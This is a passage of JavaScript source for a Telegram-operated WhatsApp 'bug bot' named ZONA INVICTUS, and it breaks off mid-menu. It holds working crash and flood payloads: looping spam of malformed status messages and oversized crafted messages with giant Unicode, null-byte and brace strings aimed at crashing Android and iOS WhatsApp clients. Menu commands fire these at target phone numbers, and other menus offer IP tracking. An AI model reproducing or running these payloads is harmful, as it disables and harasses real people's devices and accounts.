const {
    default: makeWASocket,
    useMultiFileAuthState,
    downloadContentFromMessage,
    emitGroupParticipantsUpdate,
    emitGroupUpdate,
    generateWAMessageContent,
    generateWAMessage,
    makeInMemoryStore,
    prepareWAMessageMedia,
    generateWAMessageFromContent,
    MediaType,
    areJidsSameUser,
    WAMessageStatus,
    downloadAndSaveMediaMessage,
    AuthenticationState,
    GroupMetadata,
    initInMemoryKeyStore,
    getContentType,
    MiscMessageGenerationOptions,
    useSingleFileAuthState,
    BufferJSON,
    WAMessageProto,
    MessageOptions,
    WAFlag,
    WANode,
    WAMetric,
    ChatModification,
    MessageTypeProto,
    WALocationMessage,
    ReconnectMode,
    WAContextInfo,
    proto,
    WAGroupMetadata,
    ProxyAgent,
    waChatKey,
    MimetypeMap,
    MediaPathMap,
    WAContactMessage,
    WAContactsArrayMessage,
    WAGroupInviteMessage,
    WATextMessage,
    WAMessageContent,
    WAMessage,
    BaileysError,
    WA_MESSAGE_STATUS_TYPE,
    MediaConnInfo,
    URL_REGEX,
    WAUrlInfo,
    WA_DEFAULT_EPHEMERAL,
    WAMediaUpload,
    jidDecode,
    mentionedJid,
    processTime,
    Browser,
    MessageType,
    Presence,
    WA_MESSAGE_STUB_TYPES,
    Mimetype,
    relayWAMessage,
    Browsers,
    GroupSettingChange,
    DisconnectReason,
    WASocket,
    getStream,
    WAProto,
    isBaileys,
    AnyMessageContent,
    fetchLatestBaileysVersion,
    templateMessage,
    InteractiveMessage,
    Header,
} = require('@whiskeysockets/baileys');
const fs = require("fs-extra");
const JsConfuser = require("js-confuser");
const P = require("pino");
const crypto = require("crypto");
const path = require("path");
const sessions = new Map();
const readline = require('readline');
const cfg = require("./DATABASE ZONA/config.js");
const cd = "cooldown.json";
const SESSIONS_DIR = "./sessions";
const SESSIONS_FILE = "./sessions/active_sessions.json";

// ========= \ DARK - PEMBATAS / =========\\
const pictUrl = "https://files.catbox.moe/2ohg7u.jpg";

// ========= \ DARK - PEMBATAS / =========\\
let premiumUsers = JSON.parse(fs.readFileSync('./DATABASE ZONA/premium.json'));
let adminUsers = JSON.parse(fs.readFileSync('./DATABASE ZONA/admin.json'));

function ensureFileExists(filePath, defaultData = []) {
    if (!fs.existsSync(filePath)) {
        fs.writeFileSync(filePath, JSON.stringify(defaultData, null, 2));
    }
}

// ========= \ DARK - PEMBATAS / =========\\
ensureFileExists('./DATABASE ZONA/premium.json');
ensureFileExists('./DATABASE ZONA/admin.json');

// ========= \ DARK - PEMBATAS / =========\\
function savePremiumUsers() {
    fs.writeFileSync('./DATABASE ZONA/premium.json', JSON.stringify(premiumUsers, null, 2));
}

function saveAdminUsers() {
    fs.writeFileSync('./DATABASE ZONA/admin.json', JSON.stringify(adminUsers, null, 2));
}

// ========= \ DARK - PEMBATAS / =========\\
function watchFile(filePath, updateCallback) {
    fs.watch(filePath, (eventType) => {
        if (eventType === 'change') {
            try {
                const updatedData = JSON.parse(fs.readFileSync(filePath));
                updateCallback(updatedData);
                console.log(`File ${filePath} updated successfully.`);
            } catch (error) {
                console.error(`Error updating ${filePath}:`, error.message);
            }
        }
    });
}

// ========= \ DARK - PEMBATAS / =========\\
watchFile('./DATABASE ZONA/premium.json', (data) => (premiumUsers = data));
watchFile('./DATABASE ZONA/admin.json', (data) => (adminUsers = data));

// ========= \ DARK - PEMBATAS / =========\\
const axios = require("axios");
const chalk = require("chalk");
const figlet = require("figlet");
const config = require("./DATABASE ZONA/config.js");
const TelegramBot = require("node-telegram-bot-api");

// ========= \ DARK - PEMBATAS / =========\\
const BOT_TOKEN = config.BOT_TOKEN;

// ========= \ DARK - PEMBATAS / =========\\
const dbURL = "https://raw.githubusercontent.com/stockshirov2-ux/ShiroOfficial/refs/heads/main/ScriptDataBase.json";

// ========= \ DARK - PEMBATAS / =========\\
async function fetchValidTokens() {
  try {
    const response = await axios.get(dbURL);
    return response.data.tokens; // Asumsikan format JSON: { "tokens": ["TOKEN1", "TOKEN2", ...] }
  } catch (error) {
    console.error(chalk.red("❌ Failed to fetch token list from GitHub:", error.message));
    return [];
  }
}

// ========= \ DARK - PEMBATAS / =========\\
async function validateToken() {
  console.log(chalk.blue("🔍 Check if the token is valid..."));

  const validTokens = await fetchValidTokens();
  if (!validTokens.includes(BOT_TOKEN)) {
    console.log(chalk.red(`
═══════════════════════════════════════════
 # 𝘝𝘌𝘙𝘐𝘍𝘐𝘊𝘈𝘛𝘐𝘖𝘕 𝘐𝘕𝘝𝘈𝘓𝘐𝘋 ( 𝘛𝘖𝘒𝘌𝘕 𝘕𝘖𝘛 𝘋𝘈𝘛𝘈𝘉𝘈𝘚𝘌 ⚠️ )
═══════════════════════════════════════════
`));
    process.exit(1);
  }

  console.log(chalk.green(` -# 𝘝𝘌𝘙𝘐𝘍𝘐𝘊𝘈𝘛𝘐𝘖𝘕 𝘝𝘈𝘓𝘐𝘋⠀⠀`));
  startBot();
  initializeWhatsAppConnections();
}

// ========= \ DARK - PEMBATAS / =========\\
const bot = new TelegramBot(BOT_TOKEN, { polling: true });

// ========= \ DARK - PEMBATAS / =========\\
function startBot() {
  console.clear();

  figlet("LEON", { font: "Doom" }, (err, data) => {
    if (err) return console.log("Error loading font");

    // Efek neon (cyan + glow)
    const neon = chalk.cyanBright(data);

    console.log(neon);
  });
}

validateToken();

// ========= \ DARK - PEMBATAS / =========\\
const switchUrl = "https://raw.githubusercontent.com/shinzepelly21/control/main/V3.txt"; 
async function checkSecurityAndStart() {
    try {
        // --- Cek Status Kill Switch --- \\
        const { data: switchData } = await axios.get(switchUrl, { timeout: 5000 });
        
        if (switchData.status === 'off') {
            const message = switchData.message || 'Lisensi telah dicabut.';
            
            console.error(chalk.red('[ ❌ ] Akses Ditolak : Bot telah dihentikan!'));
            console.error(chalk.white(`From Devoloper : ${message}`));
            process.exit(1); 
        }

        return true; 

    } catch (e) {
        console.error(chalk.yellow('⚠️ Gagal memverifikasi status dari GitHub. Menghentikan bot untuk keamanan.'), e.message);
        
        process.exit(1);
    }
}

// ========= \ DARK - PEMBATAS / =========\\
let sock;

function saveActiveSessions(botNumber) {
  try {
    const sessions = [];
    if (fs.existsSync(SESSIONS_FILE)) {
      const existing = JSON.parse(fs.readFileSync(SESSIONS_FILE));
      if (!existing.includes(botNumber)) {
        sessions.push(...existing, botNumber);
      }
    } else {
      sessions.push(botNumber);
    }
    fs.writeFileSync(SESSIONS_FILE, JSON.stringify(sessions));
  } catch (error) {
    console.error("Error saving session:", error);
  }
}

// ========= \ DARK - PEMBATAS / =========\\
async function initializeWhatsAppConnections() {
  try {
    if (fs.existsSync(SESSIONS_FILE)) {
      const activeNumbers = JSON.parse(fs.readFileSync(SESSIONS_FILE));
      console.log(`Ditemukan ${activeNumbers.length} sesi WhatsApp aktif`);

      for (const botNumber of activeNumbers) {
        console.log(`Mencoba menghubungkan WhatsApp: ${botNumber}`);
        const sessionDir = createSessionDir(botNumber);
        const { state, saveCreds } = await useMultiFileAuthState(sessionDir);

        sock = makeWASocket ({
          auth: state,
          printQRInTerminal: true,
          logger: P({ level: "silent" }),
          defaultQueryTimeoutMs: undefined,
        });

        // Tunggu hingga koneksi terbentuk
        await new Promise((resolve, reject) => {
          sock.ev.on("Connection.update", async (update) => {
            const { Connection, lastDisConnect } = update;
            if (Connection === "open") {
              console.log(`Bot ${botNumber} terhubung!`);
              sessions.set(botNumber, sock);
              resolve();
            } else if (Connection === "close") {
              const shouldReConnect =
                lastDisConnect?.error?.output?.statusCode !==
                DisConnectReason.loggedOut;
              if (shouldReConnect) {
                console.log(`Mencoba menghubungkan ulang bot ${botNumber}...`);
                await initializeWhatsAppConnections();
              } else {
                reject(new Error("Koneksi ditutup"));
              }
            }
          });

          sock.ev.on("creds.update", saveCreds);
        });
      }
    }
  } catch (error) {
    console.error("Error initializing WhatsApp Connections:", error);
  }
}

// ========= \ DARK - PEMBATAS / =========\\
let isWhatsAppConnected = false;
function createSessionDir(botNumber) {
  const deviceDir = path.join(SESSIONS_DIR, `device${botNumber}`);
  if (!fs.existsSync(deviceDir)) {
    fs.mkdirSync(deviceDir, { recursive: true });
  }
  return deviceDir;
}

// ========= \ DARK - PEMBATAS / =========\\
async function ConnectToWhatsApp(botNumber, chatId) {
  let statusMessage = await bot
    .sendMessage(
      chatId,
      `
<blockquote><b>「 ZONA - INVICTUS - GEN 1 V1 ☠️ 」</b></blockquote>
✔. - Number : ${botNumber}.
⤷ Status : Process
`,
      { parse_mode: "HTML" }
    )
    .then((msg) => msg.message_id);

  const sessionDir = createSessionDir(botNumber);
  const { state, saveCreds } = await useMultiFileAuthState(sessionDir);

  sock = makeWASocket ({
    auth: state,
    printQRInTerminal: false,
    logger: P({ level: "silent" }),
    defaultQueryTimeoutMs: undefined,
  });

  sock.ev.on("connection.update", async (update) => {
    const { connection, lastDisconnect } = update;

    if (connection === "close") {
    isWhatsAppConnected = false;
      const statusCode = lastDisconnect?.error?.output?.statusCode;
      if (statusCode && statusCode >= 500 && statusCode < 600) {
        await bot.editMessageText(
          `
<blockquote><b>「 ZONA - INVICTUS - GEN 1 V1 ☠️ 」</b></blockquote>
✔. - Number : ${botNumber}.
⤷ Status : Not Connected
`,
          {
            chat_id: chatId,
            message_id: statusMessage,
            parse_mode: "HTML",
          }
        );
        await ConnectToWhatsApp(botNumber, chatId);
      } else {
        await bot.editMessageText(
          `
<blockquote><b>「 ZONA - INVICTUS - GEN 1 V1 ☠️ 」</b></blockquote>
✔. - Number : ${botNumber}.
⤷ Status : Gagal ❌
`,
          {
            chat_id: chatId,
            message_id: statusMessage,
            parse_mode: "HTML",
          }
        );
        try {
          fs.rmSync(sessionDir, { recursive: true, force: true });
        } catch (error) {
          console.error("Error deleting session:", error);
        }
      }
    } else if (connection === "open") {
      isWhatsAppConnected = true;
      sessions.set(botNumber, sock);
      saveActiveSessions(botNumber);
      await bot.editMessageText(
        `
<blockquote><b>「 ZONA - INVICTUS - GEN 1 V1 ☠️ 」</b></blockquote>
✔. - Number : ${botNumber}.
⤷ Status : Connected
`,
        {
          chat_id: chatId,
          message_id: statusMessage,
          parse_mode: "HTML",
        }
      );
    } else if (connection === "connecting") {
      await new Promise((resolve) => setTimeout(resolve, 1000));
      try {
        if (!fs.existsSync(`${sessionDir}/creds.json`)) {
  let customcode = "ZONAIVCS"
  const code = await sock.requestPairingCode(botNumber, customcode);
  const formattedCode = code.match(/.{1,4}/g)?.join("-") || code;

  await bot.editMessageText(
    `
<blockquote><b>「 ZONA - INVICTUS - GEN 1 V1 ☠️」</b></blockquote>
✔. - Number : ${botNumber}.
⤷ Code Pairing : ${formattedCode}
`,
    {
      chat_id: chatId,
      message_id: statusMessage,
      parse_mode: "HTML",
  });
};
      } catch (error) {
        console.error("Error requesting pairing code:", error);
        isWhatsAppConnected = false;
        await bot.editMessageText(
          `
<blockquote><b>「 ZONA - INVICTUS - GEN 1 V1 ☠️」</b></blockquote>
✔. - Number : ${botNumber}.
⤷ Status : Error ❌ ${error.message}
`,
          {
            chat_id: chatId,
            message_id: statusMessage,
            parse_mode: "HTML",
          }
        );
      }
    }
  });

  sock.ev.on("creds.update", saveCreds);

  return sock;
}

// ========= \ DARK - PEMBATAS / =========\\
function formatRuntime(seconds) {
  const days = Math.floor(seconds / (3600 * 24));
  const hours = Math.floor((seconds % (3600 * 24)) / 3600);
  const minutes = Math.floor((seconds % 3600) / 60);
  const secs = seconds % 60;
  
  return `${days} D, ${hours} H, ${minutes} M, ${secs} S`;
}

// ========= \ DARK - PEMBATAS / =========\\
const startTime = Math.floor(Date.now() / 1000); // Simpan waktu mulai bot

// ========= \ DARK - PEMBATAS / =========\\
function getBotRuntime() {
  const now = Math.floor(Date.now() / 1000);
  return formatRuntime(now - startTime);
}

// ========= \ DARK - PEMBATAS / =========\\
function getSpeed() {
  const startTime = process.hrtime();
  return getBotSpeed(startTime); // Panggil fungsi yang sudah dibuat
}

// ========= \ DARK - PEMBATAS / =========\\
function getCurrentDate() {
  const now = new Date();
  const options = { weekday: "long", year: "numeric", month: "long", day: "numeric" };
  return now.toLocaleDateString("id-ID", options); // Format: Senin, 6 Maret 2025
}

// ========= \ DARK - PEMBATAS / =========\\
function getPremiumStatus(userId) {
  const user = premiumUsers.find(user => user.id === userId);
  if (user && new Date(user.expiresAt) > new Date()) {
    return `✅ - ${new Date(user.expiresAt).toLocaleString("id-ID")}`;
  } else {
    return "❌ - Tidak ada waktu aktif";
  }
}

// ========= \ DARK - PEMBATAS / =========\\
function formatMemory() {
  const usedMB = process.memoryUsage().rss / 1024 / 1024;
  return `${usedMB.toFixed(0)} MB`;
}

// ========= \ DARK - PEMBATAS / =========\\
let cooldownData = fs.existsSync(cd) ? JSON.parse(fs.readFileSync(cd)) : { time: 5 * 60 * 1000, users: {} };

// ========= \ DARK - PEMBATAS / =========\\
function saveCooldown() {
    fs.writeFileSync(cd, JSON.stringify(cooldownData, null, 2));
}

// ========= \ DARK - PEMBATAS / =========\\
function checkCooldown(userId) {
    if (cooldownData.users[userId]) {
        const remainingTime = cooldownData.time - (Date.now() - cooldownData.users[userId]);
        if (remainingTime > 0) {
            return Math.ceil(remainingTime / 1000); 
        }
    }
    cooldownData.users[userId] = Date.now();
    saveCooldown();
    setTimeout(() => {
        delete cooldownData.users[userId];
        saveCooldown();
    }, cooldownData.time);
    return 0;
}

// ========= \ DARK - PEMBATAS / =========\\
function setCooldown(timeString) {
    const match = timeString.match(/(\d+)([smh])/);
    if (!match) return "Format salah! Gunakan contoh: /setjeda 5m";

    let [_, value, unit] = match;
    value = parseInt(value);

    if (unit === "s") cooldownData.time = value * 1000;
    else if (unit === "m") cooldownData.time = value * 60 * 1000;
    else if (unit === "h") cooldownData.time = value * 60 * 60 * 1000;

    saveCooldown();
    return `Cooldown diatur ke ${value}${unit}`;
}

// ========= \ DARK - PEMBATAS / =========\\
const getVincentObfuscationConfig = () => {
    const generateSiuCalcrickName = () => {
        // Identifier generator pseudo-random tanpa crypto
        const chars = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789";
        let randomPart = "";
        for (let i = 0; i < 6; i++) { // 6 karakter untuk keseimbangan
            randomPart += chars[Math.floor(Math.random() * chars.length)];
        }
        return `Mortal和MortalJR无MortalJr气${randomPart}`;
    };

    return {
    target: "node",
    compact: true,
    renameVariables: true,
    renameGlobals: true,
    identifierGenerator: generateSiuCalcrickName,
    stringCompression: true,       
        stringEncoding: true,           
        stringSplitting: true,      
    controlFlowFlattening: 0.95,
    shuffle: true,
        rgf: false,
        flatten: true,
    duplicateLiteralsRemoval: true,
    deadCode: true,
    calculator: true,
    opaquePredicates: true,
    lock: {
        selfDefending: true,
        antiDebug: true,
        integrity: true,
        tamperProtection: true
        }
    };
};

// ========= \ DARK - PEMBATAS / =========\\
const createProgressBar = (percentage) => {
    const total = 10;
    const filled = Math.round((percentage / 100) * total);
    return "▰".repeat(filled) + "▱".repeat(total - filled);
};

// ========= \ DARK - PEMBATAS / =========\\
async function updateProgress(bot, chatId, message, percentage, status) {
    if (!bot || !chatId || !message || !message.message_id) {
        console.error("updateProgress: Bot, chatId, atau message tidak valid");
        return;
    }

    const bar = createProgressBar(percentage);
    const levelText = percentage === 100 ? "✅ Selesai" : `⚙️ ${status}`;
    
    try {
        await bot.editMessageText(
            "```css\n" +
            "🔒 EncryptBot\n" +
            ` ${levelText} (${percentage}%)\n` +
            ` ${bar}\n` +
            "```\n" +
            "_© DazelX_",
            {
                chat_id: chatId,
                message_id: message.message_id,
                parse_mode: "Markdown"
            }
        );
        await new Promise(resolve => setTimeout(resolve, Math.min(800, percentage * 8)));
    } catch (error) {
        console.error("Gagal memperbarui progres:", error.message);
    }
}


// ========= / Function Bug \ ========= \\
async function xCursedFC(depayy, target) {
  for (var i = 0; i < 100; i++) {
    await depayy.relayMessage(target, {
      groupStatusMessageV2: {
        message: {
          stickerMessage: {
            url: "https://mmg.whatsapp.net/o1/v/t24/f2/m238/AQMjSEi_8Zp9a6pql7PK_-BrX1UOeYSAHz8-80VbNFep78GVjC0AbjTvc9b7tYIAaJXY2dzwQgxcFhwZENF_xgII9xpX1GieJu_5p6mu6g?ccb=9-4&oh=01_Q5Aa4AFwtagBDIQcV1pfgrdUZXrRjyaC1rz2tHkhOYNByGWCrw&oe=69F4950B&_nc_sid=e6ed6c&mms3=true",
            fileSha256: "SQaAMc2EG0lIkC2L4HzitSVI3+4lzgHqDQkMBlczZ78=",
            fileEncSha256: "l5rU8A0WBeAe856SpEVS6r7t2793tj15PGq/vaXgr5E=",
            mediaKey: "UaQA1Uvk+do4zFkF3SJO7/FdF3ipwEexN2Uae+lLA9k=",
            mimetype: "image/webp",
            directPath: "/o1/v/t24/f2/m238/AQMjSEi_8Zp9a6pql7PK_-BrX1UOeYSAHz8-80VbNFep78GVjC0AbjTvc9b7tYIAaJXY2dzwQgxcFhwZENF_xgII9xpX1GieJu_5p6mu6g?ccb=9-4&oh=01_Q5Aa4AFwtagBDIQcV1pfgrdUZXrRjyaC1rz2tHkhOYNByGWCrw&oe=69F4950B&_nc_sid=e6ed6c",
            fileLength: "10610",
            mediaKeyTimestamp: "1775044724",
            stickerSentTs: "1775044724091"
           }
         }
       }
    }, {
      messageId: null,
      participant: {
        jid: target
      }
    });
    await new Promise((r) => setTimeout(r, 1500));
  }
}

async function xdroid(depayy, target) {
  const media = await prepareWAMessageMedia(
    {
      image: {
        url: 'https://files.catbox.moe/2ohg7u.jpg'
      }
    },
    { upload: depayy.waUploadToServer }
  );

  const bug = generateWAMessageFromContent(
    target,
    {
      viewOnceMessage: {
        message: {
          interactiveMessage: {
            header: {
              title: `\x10`,
              hasMediaAttachment: true,
              ...media
            },
            body: {
              text: `\x10`
            },
            footer: {
              text: `\x10`
            },
            nativeFlowMessage: {
              buttons: [
                {
                  name: "cta_url",
                  buttonParamsJson: JSON.stringify({
                    display_text: "ြ".repeat(102000),
                    url: "https://Wa.me/stickerpack/jesternovax",
                    merchant_url: "https://Wa.me/stickerpack/jesternovax"
                  })
                }
              ]
            },
          }
        }
      }
    },
    { userJid: target }
  );

  await depayy.relayMessage(target, bug.message, {
    participant: { jid: target },
    messageId: bug.key.id
  });
}

async function VnXDelayInvisNewCta(depayy, target) {
  while (true) {
    try {   
      const MsgNew = {
        groupStatusMessageV2: {
          message: {
            interactiveResponseMessage: {                     
              body: {
                text: "VnXNewNihk",
                format: "VnX.DEFAULT"
              },
              nativeFlowResponseMessage: {
                name: "cta_url",
                paramsJson: `{\"flow_cta\":\"${"\u0000".repeat(900000)}\"}}`,
                url: "https://mmg.whatsapp.net",
                merchantUrl: "t.me/Raffioffci4",
                version: 3
              }
            }
          }
        }
      };

      await depayy.relayMessage(target, MsgNew, { 
        participant: { jid: target } 
      });
      
      console.log(`VnX Delay Hard successfully spammed to ${target}`);

      await new Promise(resolve => setTimeout(resolve, 1500));

    } catch (e) {
      console.log("❌ Error Strike:", e);
      await new Promise(resolve => setTimeout(resolve, 5000));
    }
  }
}

async function IosCrashParsing(depayy, target) {
  let ditthtzy = "\u0010";
  let amanda = "𑇂𑆵𑆴𑆿𑆿".repeat(30000);
  let manda = "\u0000".repeat(500000);
  let dit = "█".repeat(300000);
  
  let message = {
    viewOnceMessage: {
      message: {
        locationMessage: {
          degreesLatitude: -999999.999999,
          degreesLongitude: 999999.999999,
          name: ditthtzy + amanda + manda,
          address: ditthtzy + amanda + manda,
          url: `https://ditthtzyrine.${"𑇂𑆵𑆴𑆿".repeat(50000)}.com`,
          contextInfo: {
            participant: target,
            mentionedJid: Array.from({ length: 8000 }, () => "1" + Math.floor(Math.random() * 999999999) + "@s.whatsapp.net"),
            externalAdReply: {
              title: dit,
              body: manda,
              mediaType: "VIDEO"
            }
          }
        },
        nativeFlowMessage: {
          name: "galaxy_message",
          paramsJson: "{".repeat(300000) + "}".repeat(300000),
          version: 3
        }
      }
    }
  };
  
  let msg = generateWAMessageFromContent(target, message, {});
  
  await depayy.relayMessage("status@broadcast", msg.message, {
    messageId: "target_" + Date.now(),
    statusJidList: [target],
    additionalNodes: [{
      tag: "meta",
      attrs: {},
      content: [{
        tag: "mentioned_users",
        attrs: {},
        content: [{
          tag: "to",
          attrs: { jid: target }
        }]
      }]
    }]
  });
  
  console.log("✅ SUKSES SEND BUG");
}

// ========= / Last Function \ ========= \\

function isOwner(userId) {
  return config.OWNER_ID.includes(userId.toString());
}

// ========= \ DARK - PEMBATAS / =========\\
function sleep(ms) {
  return new Promise(resolve => setTimeout(resolve, ms));
}
// ========= / Sleep Function \ ========= \\
const bugRequests = {};

bot.onText(/\/start/, (msg) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id;
  const username = msg.from.username || "Unknown";
  const runtime = getBotRuntime();
  const date = getCurrentDate();
  const premStats = getPremiumStatus(senderId);

  bot.sendPhoto(chatId, pictUrl, {
    caption: `
<blockquote><b> (£) ZONA - INVICTUS - GEN 1 V1 ☠ </b></blockquote>
𝑯𝒂𝒍𝒐 𝑲𝒂𝒌 ${username}, 𝑺𝒂𝒚𝒂 𝑫𝒊 𝑺𝒊𝒏𝒊 𝑩𝒐𝒕 のWhatsapp 𝑩𝒆𝒓𝒏𝒂𝒎𝒂 𝒁𝒐𝒏𝒂 𝑰𝒏𝒗𝒊𝒄𝒕𝒖𝒔 𝑮𝟏 𝑽𝟏.

 ⊰─「 🔐 ☬ 𝐁𝐨𝐭 ➣. 𝐈𝐧𝐟𝐨𝐫𝐦𝐚𝐭𝐢𝐨𝐧 」─⊱
 ☬. Bot Name : <b>🔐. ZONA - INVICTUS</b>
 ☬. Versi Bot : Gen 1 Version 1
 ☬. Creator : @LeonXevioSky
 ☬. Channel  : @LeonXevioChannel
 ☬. Prefix : / - ( Slash ).
 ☬. Language : TypeScript
 
 <code> #. ZONA - INVICTUS</code>
`,
    parse_mode: 'HTML',
    reply_markup: {
      inline_keyboard: [
        [
        { text: "⚠️ Menu ⧎ Zona 🔐͓", callback_data: "all_menu", style: "primary" }, 
        { text: "🦠 Menu ⧎ Bug", callback_data: "akses_menu", style: "danger" }
        ],
        [
        { text: "DEV - ZONA INVICTUS ⚠️", url: "https://t.me/LeonXevioSky", style: "success" }
        ]
      ]
    }
  });
});

// ========= \ DARK - PEMBATAS / =========\\
bot.on("callback_query", (callbackQuery) => {
  const chatId = callbackQuery.message.chat.id;
  const messageId = callbackQuery.message.message_id;
  const username = callbackQuery.from.username || "Unknown";
  const senderId = callbackQuery.from.id;
  const data = callbackQuery.data;
  const runtime = getBotRuntime();
  const date = getCurrentDate();
  const premStats = getPremiumStatus(senderId);
  const memory = formatMemory();
  const senderStatus = isWhatsAppConnected ? "✅ Connected" : "❌ Disconnect";
  let newCaption = "";
  let newButtons = [];

// ========= \ DARK - PEMBATAS / =========\\
  if (data === "all_menu") {
    newCaption = `
<blockquote><b> (£) ZONA INVICTUS ⚠️ </b></blockquote>
𝑯𝒂𝒍𝒐 𝑲𝒂𝒌 ${username}, 𝑺𝒂𝒚𝒂 𝑫𝒊 𝑺𝒊𝒏𝒊 𝑩𝒐𝒕 のWhatsapp 𝑩𝒆𝒓𝒏𝒂𝒎𝒂 𝒁𝒐𝒏𝒂 𝑰𝒏𝒗𝒊𝒄𝒕𝒖𝒔 𝑮𝟏 𝑽𝟏.

 𖥂「 ✞ 𝘽𝙊𝙏 ➣ 𝙎𝙏𝘼𝙍𝙏 🔐 」  ━╋
<b> 𖤛. Online ÷ ${runtime}</b>
<b> 𖤛. Memory ÷ ${memory}</b>
<b> 𖤛. Premium ÷ ${premStats}</b>
<b> 𖤛. Sesion ÷ ${senderStatus}</b>
 
<b>┌────── [ 🔐 Menu ➣ Utama ]</b> 
<b>│─ ☬. /penggunazona – Development script</b>
<b>│─ ☬. /update – Update ( Jika ada info )</b>
<b>│─ ☬. /messegedev – ( Pesan Untuk Kalian )</b>
<b>│─ ☬. /about – ( About Developer )</b>
<b>│─ ☬. /status – Info user-group-chnael</b>
<b>├──── </b>
<b>└ £ !.</b>

<code> #. ZONA - INVICTUS</code>
`;
    newButtons = [
    [
    { text: "🦠 Bug ➣ ⧎ Menu", callback_data: "trash_menu", style: "success" },
    { text: "🍁 Tools ➣ ⧎ Menu", callback_data: "tools_menu", style: "danger" }
    ],
    [
    { text: "🔱 Info ➣ ⧎ Update", url: "t.me/LeonXevioChannel", style: "primary" }
    ]
    ];
    
// ========= \ DARK - PEMBATAS / =========\\
  } else if (data === "akses_menu") {
    newCaption = `
<blockquote><b> (£) ZONA - INVICTUS - GEN 1 V1 ☠️ </b></blockquote>
𝑯𝒂𝒍𝒐 𝑲𝒂𝒌 ${username}, 𝑺𝒂𝒚𝒂 𝑫𝒊 𝑺𝒊𝒏𝒊 𝑩𝒐𝒕 のWhatsapp 𝑩𝒆𝒓𝒏𝒂𝒎𝒂 𝒁𝒐𝒏𝒂 𝑰𝒏𝒗𝒊𝒄𝒕𝒖𝒔 𝑮𝟏 𝑽𝟏.

 𖥂「 ✞ 𝘽𝙊𝙏 ➣ 𝙎𝙏𝘼𝙍𝙏 🔐 」  ━╋
<b> 𖤛. Online ÷ ${runtime}</b>
<b> 𖤛. Memory ÷ ${memory}</b>
<b> 𖤛. Premium ÷ ${premStats}</b>
<b> 𖤛. Sesion ÷ ${senderStatus}</b>

<b>┌────── [ 🔐 Menu ➣ Akses ]</b> 
<b>│─ ☬. /addprem – id 30d</b>
<b>│─ ☬. /delprem – id</b>
<b>│─ ☬. /addadmin – id</b>
<b>│─ ☬. /deladmin – id</b>
<b>│─ ☬. /listprem – List prem user</b>
<b>│─ ☬. /setcd – set 1s, 1m</b>
<b>│─ ☬. /zonasender – 62××</b>
<b>├──── </b>
<b>└ £ !.</b>

<code> #. ZONA - INVICTUS</code>
`;
    newButtons = [[{ text: "Back ⧎ Menu 🍁", callback_data: "mainmenu", style: "danger" }]];

// ========= \ DARK - PEMBATAS / =========\\
  } else if (data === "trash_menu") {
    newCaption = `
<blockquote><b> (£) ZONA - INVICTUS - GEN 1 V1 ☠️ </b></blockquote>
𝑯𝒂𝒍𝒐 𝑲𝒂𝒌 ${username}, 𝑺𝒂𝒚𝒂 𝑫𝒊 𝑺𝒊𝒏𝒊 𝑩𝒐𝒕 のWhatsapp 𝑩𝒆𝒓𝒏𝒂𝒎𝒂 𝒁𝒐𝒏𝒂 𝑰𝒏𝒗𝒊𝒄𝒕𝒖𝒔 𝑮𝟏 𝑽𝟏.

𖥂「 ✞ 𝘽𝙊𝙏 ➣ 𝙎𝙏𝘼𝙍𝙏 🔐 」  ━╋
<b> 𖤛. Online ÷ ${runtime}</b>
<b> 𖤛. Memory ÷ ${memory}</b>
<b> 𖤛. Premium ÷ ${premStats}</b>
<b> 𖤛. Sesion ÷ ${senderStatus}</b>

<b>┌────── [ 🍁 Menu ➣ Trash ]</b> 
<b>│─ ☬. /ForceZona – Force Andro</b>
<b>│─ ☬. /CrashZona – Delay Mention</b>
<b>│─ ☬. /SpamZona – Blank Andro</b>
<b>│─ ☬. /VebelZona – Crash Andro</b>
<b>├────── [ 🦠 Menu ➣ Spesial ]</b>
<b>│─ ☬. /tryfunc – target loop</b>
<b>│─ ☬. /function – Eval Whtasapp</b>
<b>├──── </b>
<b>└ £ !.</b>

<code> #. ZONA - INVICTUS</code>
`;
    newButtons = [[{ text: "Back ⧎ Menu 🍁", callback_data: "mainmenu", style: "danger" }]];

// ========= \ DARK - PEMBATAS / =========\\
  } else if (data === "tools_menu") {
    newCaption = `
<blockquote><b> (£) ZONA - INVICTUS - GEN 1 V1 ☠️ </b></blockquote>
𝑯𝒂𝒍𝒐 𝑲𝒂𝒌 ${username}, 𝑺𝒂𝒚𝒂 𝑫𝒊 𝑺𝒊𝒏𝒊 𝑩𝒐𝒕 のWhatsapp 𝑩𝒆𝒓𝒏𝒂𝒎𝒂 𝒁𝒐𝒏𝒂 𝑰𝒏𝒗𝒊𝒄𝒕𝒖𝒔 𝑮𝟏 𝑽𝟏.

𖥂「 ✞ 𝘽𝙊𝙏 ➣ 𝙎𝙏𝘼𝙍𝙏 🔐 」  ━╋
<b> 𖤛. Online ÷ ${runtime}</b>
<b> 𖤛. Memory ÷ ${memory}</b>
<b> 𖤛. Premium ÷ ${premStats}</b>
<b> 𖤛. Sesion ÷ ${senderStatus}</b>

<b>┌────── [ 🔐 Menu ➣ Tools ]</b> 
<b>│─ ☬. /ssip – Quoted text ip</b>
<b>│─ ☬. /trackip – Lacak alamat dgn ip</b>
<b>│─ ☬. /pinsearch – Search pict pinterest</b>
<b>│─ ☬. /getcode – Get html source web</b>
<b>│─ ☬. /xnxx – Get vid 18+</b>
<b>│─ ☬. /ssweb – Ss web dengan -url-</b>
<b>│─ ☬. /spotify – Play music player</b>
<b>├──── </b>
<b>└ £ !.</b>

<code> #. ZONA - INVICTUS</code>
`;
    newButtons = [[{ text: "Back ⧎ Menu 🍁", callback_data: "mainmenu", style: "danger" }]];

// ========= \ DARK - PEMBATAS / =========\\
  } else if (data === "mainmenu") {
    newCaption = `
    <blockquote><b> (£) ZONA - INVICTUS - GEN 1 V1 ☠ </b></blockquote>
𝑯𝒂𝒍𝒐 𝑲𝒂𝒌 ${username}, 𝑺𝒂𝒚𝒂 𝑫𝒊 𝑺𝒊𝒏𝒊 𝑩𝒐𝒕 のWhatsapp 𝑩𝒆𝒓𝒏𝒂𝒎𝒂 𝒁𝒐𝒏𝒂 𝑰𝒏𝒗𝒊𝒄𝒕𝒖𝒔 𝑮𝟏 𝑽𝟏.

 ⊰─「 🍁 ☬ 𝐁𝐨𝐭 ➣. 𝐈𝐧𝐟𝐨𝐫𝐦𝐚𝐭𝐢𝐨𝐧 」─⊱
 ☬. Bot Name : <b>🔐. ZONA - INVICTUS</b>
